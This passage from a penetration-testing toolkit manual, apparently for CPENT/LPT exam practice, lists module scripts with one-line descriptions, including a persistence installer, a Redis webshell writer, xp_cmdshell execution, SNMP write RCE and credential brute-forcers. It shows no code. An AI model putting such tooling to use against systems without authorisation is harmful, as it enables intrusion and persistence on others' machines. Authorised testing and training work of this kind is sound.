| **Privilege Escalation**| `modules/privesc/linux_privesc.sh` | Comprehensive Linux privilege escalation enumeration |
| **Privilege Escalation**| `modules/privesc/windows_privesc.sh` | Comprehensive Windows privilege escalation enumeration |
| **Privilege Escalation**| `modules/privesc/cron_monitor.sh` | Real-time process and cron monitoring with /proc diffing |
| **Privilege Escalation**| `modules/privesc/docker_escape.sh` | Container escape detection (socket exposure, privileged mounts) |
| **Privilege Escalation**| `modules/privesc/persistence.sh` | Linux/Windows persistence installer (cron, SSH, registry, services) |
| **Reporting & Proof** | `modules/reporting/proof_collector.sh` | Automated `proof.txt` collector, screenshotter & exam ZIP builder |
| **Reporting & Proof** | `modules/reporting/network_map.sh` | ASCII network topology mapper and host inventory generator |
| **Reporting & Proof** | `modules/reporting/hash_crack.sh` | Hash identification and automated Hashcat/John cracker |
| **Reporting & Proof** | `modules/reporting/web_screenshot.sh` | Automated screenshots for all discovered web endpoints |
| **Reporting & Proof** | `modules/reporting/final_report.sh` | Markdown penetration testing report generator |
| **Reporting & Proof** | `modules/reporting/finding_tracker.sh`| Vulnerability finding tracker and severity scorer |
| **Reporting & Proof** | `modules/reporting/pivot_tracker.sh` | Multi-hop pivot route recorder and visualizer |
| **Reporting & Proof** | `modules/reporting/roe_template.sh` | Rules of Engagement draft + scope-creep escalation checklist generator |
| **Services** | `modules/services/snmp_exploit.sh` | SNMP community bruteforce, full walk, and Net-SNMP write RCE |
| **Services** | `modules/services/devops_enum.sh` | Docker, Kubernetes, SaltStack, Elasticsearch, Mongo enum |
| **Services** | `modules/services/ssh_enum.sh` | SSH authentication audit, key check, and version exploit search |
| **Services** | `modules/services/ftp_enum.sh` | FTP anonymous check, version exploit audit, and file scraper |
| **Services** | `modules/services/database_enum.sh` | MySQL, MSSQL, PostgreSQL, and Redis database prober |
| **Recon** | `modules/recon/osint.sh` | Passive OSINT (WHOIS, DNS, crt.sh, Shodan, Wayback, Google Dorks) |
| **Recon** | `modules/recon/custom_wordlist.sh` | Target-tailored wordlist generator using CeWL and mutations |
| **Recon** | `modules/recon.sh` | Fast ICMP/TCP initial network host discovery sweep |
| **Recon** | `modules/recon/ai_pentest_helper.sh` | AI-assisted pentesting prompt templates & governance checklist |
| **Protocol Enum** | `modules/smb_enum.sh` | SMB share, user, null session, and EternalBlue audit |
| **Protocol Enum** | `modules/ldap_enum.sh` | LDAP naming contexts, schema, and user dumper |
| **Protocol Enum** | `modules/kerberos_enum.sh` | Kerberos user enumeration via kerbrute |
| **Protocol Enum** | `modules/rpc_enum.sh` | RPC endpoint mapper and null session user lister |
| **Protocol Enum** | `modules/nfs_enum.sh` | NFS export dumper and `no_root_squash` checker |
| **Protocol Enum** | `modules/dns_enum.sh` | DNS zone transfer (`AXFR`) and record enumeration |
| **Protocol Enum** | `modules/rdp_enum.sh` | RDP BlueKeep check, NLA status, and user bruteforcer |
| **Protocol Enum** | `modules/winrm_enum.sh` | WinRM service detection and Evil-WinRM launcher |
| **Protocol Enum** | `modules/snmp_enum.sh` | SNMP v1/v2c/v3 user and interface enumerator |
| **Protocol Enum** | `modules/mysql_enum.sh` | MySQL authentication and database schema dumper |
| **Protocol Enum** | `modules/mssql_enum.sh` | MSSQL xp_cmdshell code execution and hash dumper |
| **Protocol Enum** | `modules/postgres_enum.sh` | PostgreSQL schema dumper and RCE helper |
| **Protocol Enum** | `modules/redis_enum.sh` | Redis unauthenticated key dump and webshell writer |
| **Protocol Enum** | `modules/udp_enum.sh` | Common UDP service scanner (SNMP, DNS, NTP, TFTP) |
| **Protocol Enum** | `modules/http_enum.sh` | HTTP methods, robots.txt, and header analysis |
| **Protocol Enum** | `modules/tls_enum.sh` | SSL/TLS cipher audit and certificate extractor |
| **Protocol Enum** | `modules/iis_enum.sh` | Microsoft IIS short filename (`~1`) and tilde scanner |
| **Protocol Enum** | `modules/telnet_enum.sh` | Telnet banner grabber and credential prober |
| **Protocol Enum** | `modules/vnc_enum.sh` | VNC unauthenticated login and security type checker |
| **Reference** | `modules/cheatsheet.sh` | Master quick-reference for commands across all 5 ranges |

---

*Manual generated and validated for the CPENT & LPT (Master) toolkit. All 103 modules verified operational.*
